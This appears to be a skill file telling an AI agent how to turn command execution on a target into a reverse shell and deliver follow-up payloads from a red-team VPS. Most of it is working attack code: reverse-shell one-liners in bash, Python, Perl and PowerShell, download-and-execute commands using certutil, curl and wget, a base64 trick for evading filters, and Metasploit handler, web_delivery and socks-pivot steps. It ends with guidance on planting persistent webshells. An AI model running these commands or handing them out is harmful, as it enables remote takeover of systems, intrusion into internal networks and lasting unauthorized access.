---
name: shell-handler
description: "Reverse shells and payload delivery: run MSF/nc/socat listeners on the VPS to receive a shell, or have the target pull the payload itself"
whenToUse: When RCE/command execution needs a callback, when delivering follow-up payloads, or when turning one-shot command execution into an interactive session
role: exploit
enabled: true
---

# Reverse Shells and Payload Delivery (Gaining a Callback Session)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local configuration,
> written on first use by `bash $DSH_HOME/redteam/setup.sh` into `$DSH_HOME/.env`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it has never been configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution ≠ a session**. A one-shot `?cmd=whoami` only proves that a hole exists; it cannot sustain operations. This skill turns "can execute commands"
into a **stable, interactive, reusable** callback session, and delivers follow-up payloads (shells, tunnels, scanners).

## Local Infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder/Godzilla shells already synced) |
| Listening port range | `9000-9999` |
| Session management | `tmux` (a listener must run inside tmux; otherwise a disconnect loses it) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (`exploit/multi/handler`, `exploit/multi/script/web_delivery` verified present) |

Companion skills: `vps-reverse-shell` (concrete VPS login and listener operations), `webshell-toolkit` (landing Behinder/Godzilla shells).

## 1. Selection: What to Use When

| Scenario | Usage |
| --- | --- |
| **Temporary verification** (run one command and see the echo) | `nc -lvnp <port>` + a target-side bash/python callback; stop there if it is enough |
| **Long-term operation / file transfer / opening a tunnel** (**primary**) | **MSF `multi/handler`** (auto-reconnect, meterpreter upgrade, can open socks) |
| **Target can only reach HTTP(S)** | `web_delivery` (MSF generates a one-liner; the target pulls the payload itself) |
| **Windows target, need stability** | MSF handler + `shell_to_meterpreter` upgrade |
| **Need to proxy intranet traffic back** | After getting a shell, do **not** proxy through the shell; land a WebShell and use `suo5-tunnel` (see the skill) |

## 2. MSF handler (recommended primary)

```bash
# 1) Start the listener inside tmux on the VPS (local or VPS both work; watch the callback direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # Key: do not exit when a session drops; keep waiting for reconnects
msf6 > exploit -j                    # Background listener
```

**Check the port is free before listening**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

Full example of one-shot delivery plus session capture:
```bash
# Target side (assuming a command execution point exists)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# Without bash, use another one (see the table below)
```

## 3. One-Line Reverse Shells per Language (choose per target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (watch escaping and execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - certutil downloads the payload, then execute it
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - curl/wget download the payload
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes are blocked, base64-encode the command and decode it on the target:
```bash
# Generate (locally)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# Execute on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress is possible)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets first to see the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-liner (of the form python -c "import urllib.request;..."),
# paste it into the target's command execution point → the target pulls the payload → the session is established
```

## 5. Upgrade and Persistence

```bash
# Upgrade a shell to meterpreter (enables socks, file transfer, privilege escalation)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# Open an intranet socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# Then point proxychains at 127.0.0.1:1080 to enter the intranet
```
> ⚠️ Scoring rule: **a proxy opened only on your own VPS does not count as a tunnel**. Intranet targets reached through meterpreter autoroute count as
> `entry_kind=target-agent` (forwarded through a controlled process on the target); when registering `redteam_tunnel_add`, state the target-side end explicitly.

## 6. Discipline (mandatory)

1. **Listeners must run inside tmux**: an SSH disconnect kills the listener and the session is lost. `tmux new -s handler` / `tmux a -t handler`.
2. **Probe port occupancy first**, and allow the port in the VPS security group; do not open too many listeners on one machine at once (use the 9000-9999 range in order).
3. **A reverse shell means "the target connects out"**: when the target's egress is restricted, try HTTP(S) egress first (80/443/8080);
   if it cannot reach out at all, only WebShell + tunnel (`suo5-tunnel`) remains.
4. **Do not run payloads that restart services on production systems**; for privilege-escalation/kernel-exploit work, assess the restart risk first.
5. **Register sessions**: once you get a shell, immediately record its usable state with `redteam_session_check`; for tunnel registration see `redteam_tunnel_add`.

## 7. Output and Store Recording (Mandatory)

1. **Score immediately once a callback session is obtained**: `redteam_score_hit` (`server-host` / `server-host`), with `evidence` reading "asset | shell type and privilege" (e.g. `10.0.0.5|root shell(uid=0)`).
2. **Record the session**: `redteam_access_add` (`method=reverse-shell`, stating `target`, `user`, `privilege`, and the listen address and port).
3. **Record the tunnel** (if you entered the intranet through it): `redteam_tunnel_add`, with `entry_kind` stating the target-side end explicitly
   (`target-outbound`=the target calls back or runs an frp client, `target-http`=suo5 through a target WebShell, `target-agent`=forwarding through a controlled process on the target),
   then measure connectivity with `redteam_session_check`.
4. For every key action, `redteam_chain_add`: `stage_code=internet` (internet-side access) / `boundary` (tunnel setup) / `internal`,
   **the exact command in `tool`** (including the full reverse command or MSF configuration), and a response summary in `result` (e.g. `uid=0(root) gid=0(root)`).
5. **Hand over an entry point the user can reuse**: prefer landing a **Behinder/Godzilla shell** (skill `webshell-toolkit`) — the user can connect from the console directly;
   explain that a temporary reverse session is "a one-off session, not a deliverable entry point".
